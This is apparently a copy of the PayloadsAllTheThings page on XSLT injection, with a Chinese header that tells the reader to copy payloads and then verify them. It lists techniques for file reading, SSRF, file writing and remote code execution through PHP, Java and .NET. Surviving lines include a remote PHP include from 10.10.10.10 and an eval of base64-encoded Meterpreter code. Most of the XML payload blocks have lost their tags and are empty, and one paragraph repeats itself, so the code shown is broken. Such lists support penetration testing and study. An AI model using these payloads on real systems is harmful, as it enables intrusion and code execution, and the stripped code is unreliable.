# XSLT 注入（XSLT Injection）

> 来源：PayloadsAllTheThings · MIT · 路径 `XSLT Injection/`
> 用法：先看「入口/触发」→ 抄载荷 → 用「验证」一节的判据确认，别把「载荷能发出去」当成漏洞成立。
> Processing an un-validated XSL stylesheet can allow an attacker to change the structure and contents of the resultant XML, include arbitrary files from the file system, or execute arbitrary code

## Tools

No known tools currently exist to assist with XSLT exploitation.

## Methodology

### Determine the Vendor and Version

```xml


  
 
  

```

```xml


Version: 
Vendor: 
Vendor URL: 


```

### External Entity

Don't forget to test for XXE when you encounter XSLT files.

```xml

]>

  
    Fruits &ext_file;:
    
      - : 
    
  

```

### Read Files and SSRF Using Document

```xml


  
    
    
    
    Fruits:
    
      - : 
    
  

```

### Write Files with EXSLT Extension

EXSLT, or Extensible Stylesheet Language Transformations, is a set of extensions to the XSLT (Extensible Stylesheet Language Transformations) language. EXSLT, or Extensible Stylesheet Language Transformations, is a set of extensions to the XSLT (Extensible Stylesheet Language Transformations) language.

```xml


  
    
      Hello World!
    
  

```

### Remote Code Execution with PHP Wrapper

Execute the function `readfile`.

```xml


```

Execute the function `scandir`.

```xml

  
    
  

```

Execute a remote php file using `assert`

```xml


  
    include("http://10.10.10.10/test.php")
  
  


```

Execute a PHP meterpreter using PHP wrapper.

```xml

  
    
      eval(base64_decode('Base64-encoded Meterpreter code'))
    
    
  

```

Execute a remote php file using `file_put_contents`

```xml

  
    
  

```

### Remote Code Execution with Java

```xml
  
    
      
      
      
      
    
  
```

```xml


.

```

### Remote Code Execution with Native .NET

```xml

    
      
    
    
      
        
          
          
            
          
          
        
      
    

```

```xml


  
  --- BEGIN COMMAND OUTPUT ---
 
  --- END COMMAND OUTPUT ---
  

```

## Labs

- [Root Me - XSLT - Code execution](https://www.root-me.org/en/Challenges/Web-Server/XSLT-Code-execution)

## References

- [From XSLT code execution to Meterpreter shells - Nicolas Grégoire (@agarri) - July 2, 2012](https://web.archive.org/web/20190820014239/https://www.agarri.fr/blog/archives/2012/07/02/from_xslt_code_execution_to_meterpreter_shells/index.html)
- [XSLT Injection - Fortify - January 16, 2021](http://web.archive.org/web/20210116001237/https://vulncat.fortify.com/en/detail?id=desc.dataflow.java.xslt_injection)
- [XSLT Injection Basics - Saxon - Hunnic Cyber Team - August 21, 2019](http://web.archive.org/web/20190821174700/https://blog.hunniccyber.com/ektron-cms-remote-code-execution-xslt-transform-injection-java/)
- [Getting XXE in Web Browsers using ChatGPT - Igor Sak-Sakovskiy - May 22, 2024](https://web.archive.org/web/20260121165846/https://swarm.ptsecurity.com/xxe-chrome-safari-chatgpt/)
- [XSLT injection lead to file creation - PT SWARM (@ptswarm) - May 30, 2024](https://web.archive.org/web/20241006180803/https://twitter.com/ptswarm/status/1796162911108255974/photo/1)